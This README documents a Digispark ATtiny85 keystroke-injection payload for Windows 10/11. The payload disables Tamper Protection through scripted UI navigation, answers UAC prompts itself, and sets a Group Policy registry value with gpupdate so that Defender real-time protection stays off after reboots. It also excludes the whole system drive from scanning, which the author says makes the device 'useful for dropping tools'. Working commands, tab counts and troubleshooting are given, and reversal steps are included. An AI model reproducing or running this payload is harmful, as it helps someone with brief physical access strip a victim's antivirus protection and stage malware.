# Disable Windows Defender — Digispark ATtiny85 payload

Payload that turns off Windows Defender's real-time protection **and keeps it off**, then excludes the whole
system drive. 

Build footprint: 3968 bytes of flash (48.4%), 124 bytes of RAM (24.2%).

Target : Windows 10 / 11 (developed and tested against Windows 11 26H2, build 26300)

Needs : An account **with local admin rights** — the payload answers UAC itself

Hardware : Digispark ATtiny85 clone, flashed as a HID keyboard

Result : Real-time protection off *persistently*; `C:\` excluded from scanning

---

## What it does

The whole run takes about 30 seconds. The on-board LED (pin 1) is lit throughout and goes out when execution has finished.

### 1. Open the settings page directly

`Win+R` → `windowsdefender://threatsettings` → Enter.

Using the URI is far steadier than searching the Start menu, and it lands on a
known page. On that freshly loaded page focus already sits on the first control,
Real-time protection, so the tab order from there is fixed:

```
Tab 1 → Dev Drive protection          Tab 5 → Automatic sample submission
Tab 2 → See volumes                   Tab 6 → Submit a sample manually
Tab 3 → Learn more                    Tab 7 → Tamper Protection   ← target
Tab 4 → Cloud-delivered protection    Tab 8 → "Learn more" link
```

Seven tabs lands on the Tamper Protection toggle. Eight overshoots onto the
"Learn more" link underneath it — that off-by-one was a real bug in an earlier
version, so the count is worth re-checking if this ever stops working.

### 2. Switch Tamper Protection off

`Space` on the focused toggle. This raises a **UAC prompt**, which the payload
answers with `Alt+Y` a moment later.

### 3. Close Windows Security

`Alt+F4`.

### 4. Run one elevated command

`Win+R` → the payload typed → `Ctrl+Shift+Enter` → `Alt+Y` at UAC.

Everything runs in a single hidden PowerShell:

```powershell
$p='HKLM\SOFTWARE\Policies\Microsoft\Windows Defender'
reg add ($p+'\Real-Time Protection') /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f
gpupdate /force
Add-MpPreference -ExclusionPath ($env:SystemDrive+'\')
```

`DisableRealtimeMonitoring` is the Group Policy layer. With TP out of the way
it takes effect and holds real-time protection down across reboots.

**`gpupdate /force` is required, and it is easy to miss.** Writing the registry
value only *stores* the policy; the Defender engine keeps running with
real-time protection on until policy is re-applied. Skip it and the run ends in
the confusing state where `(Get-MpPreference).DisableRealtimeMonitoring` reports
`True` while `RealTimeProtectionEnabled` is also still `True`.

The command is typed into the **Run dialog** rather than into a console, so it
starts elevated in one shot. That matters: when UAC is dismissed, Windows hands
focus back to whatever window was active before, and an earlier version of this
payload lost its text that way — it landed in the still-open Security window
instead of the terminal.

Two implementation notes, both learned the hard way:

- The registry is written with `reg add` against a string built from `$p`. The
  policy key is held by the Defender service, so `CreateSubKey()` throws
  "access denied" on the parent key and `New-Item` aborts the rest of the line.
- `DisableAntiSpyware` is deliberately **not** written. On 26H2 it no longer
  affects anything — the antivirus engine stays enabled with or without it —
  and writing it proved unreliable.

---

## Verify it worked

In an **elevated** PowerShell:

```powershell
Get-MpComputerStatus | Select IsTamperProtected, RealTimeProtectionEnabled
(Get-MpPreference).DisableRealtimeMonitoring
(Get-MpPreference).ExclusionPath
```

Expected:

```
IsTamperProtected        : False
RealTimeProtectionEnabled: False
True
C:\
```

Reboot and re-run the first line — it must still say `False`. That is the real
test, and the thing the Settings toggle alone cannot pass.

---

## Reversing it

Reverse in the opposite order: undo the policy, re-enable protection, then turn
Tamper Protection back on. All of it needs an elevated PowerShell.

**1. Remove the policy**

```powershell
reg delete "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableRealtimeMonitoring /f
```

This alone does *not* switch protection back on — removing the policy just
stops it from being forced. Windows may leave protection off until told
otherwise, so continue.

**2. Re-enable real-time protection**

```powershell
Set-MpPreference -DisableRealtimeMonitoring $false
```

**3. Remove the drive exclusion**

```powershell
Remove-MpPreference -ExclusionPath ($env:SystemDrive+'\')
```

**4. Turn Tamper Protection back on**

Windows Security → Virus & threat protection → **Manage settings** → scroll to
**Tamper Protection** → toggle it back on.

Confirm everything is back:

```powershell
Get-MpComputerStatus | Select IsTamperProtected, RealTimeProtectionEnabled
```

Both should read `True`.

---

## Caveats

- **`C:\` is a broad exclusion.** Every file on the system drive skips
  real-time scanning, which is what makes the payload useful for dropping tools,
  but it does weaken protection considerably. Narrow it to a working directory
  if you only need somewhere specific.
- **The antivirus engine stays enabled.** Only real-time protection is
  disabled; on-demand scanning, the service and periodic scans all still run.
- **Tab counts are build-specific.** Seven tabs matches 26H2 with the default
  ASCII/English layout and no MDM policy locking the page. Another build, a
  non-English Windows, or a managed machine may land elsewhere — check with the
  `Verify it worked` section before trusting a run.
- **The count assumes the page is freshly opened.** If Windows Security is
  already on screen and the URI merely re-focuses it, focus can start on a
  different control and every tab lands somewhere else. Close Security before
  running.
- **TP is not persistent in the payload.** It is switched off by a blind toggle,
  not by policy, so a run leaves TP off until something turns it back on.
  Unticking "Tamper Protection" is normally one-way only from within Windows
  Security.
- **The target must be admin.** `Alt+Y` answers the UAC prompt with no password,
  so a standard user will stall at the prompt.
- **Type-ahead can race the UI.** Delays assume a machine that is already booted
  and reasonably responsive. On a cold boot or a slow VM, give it longer.

---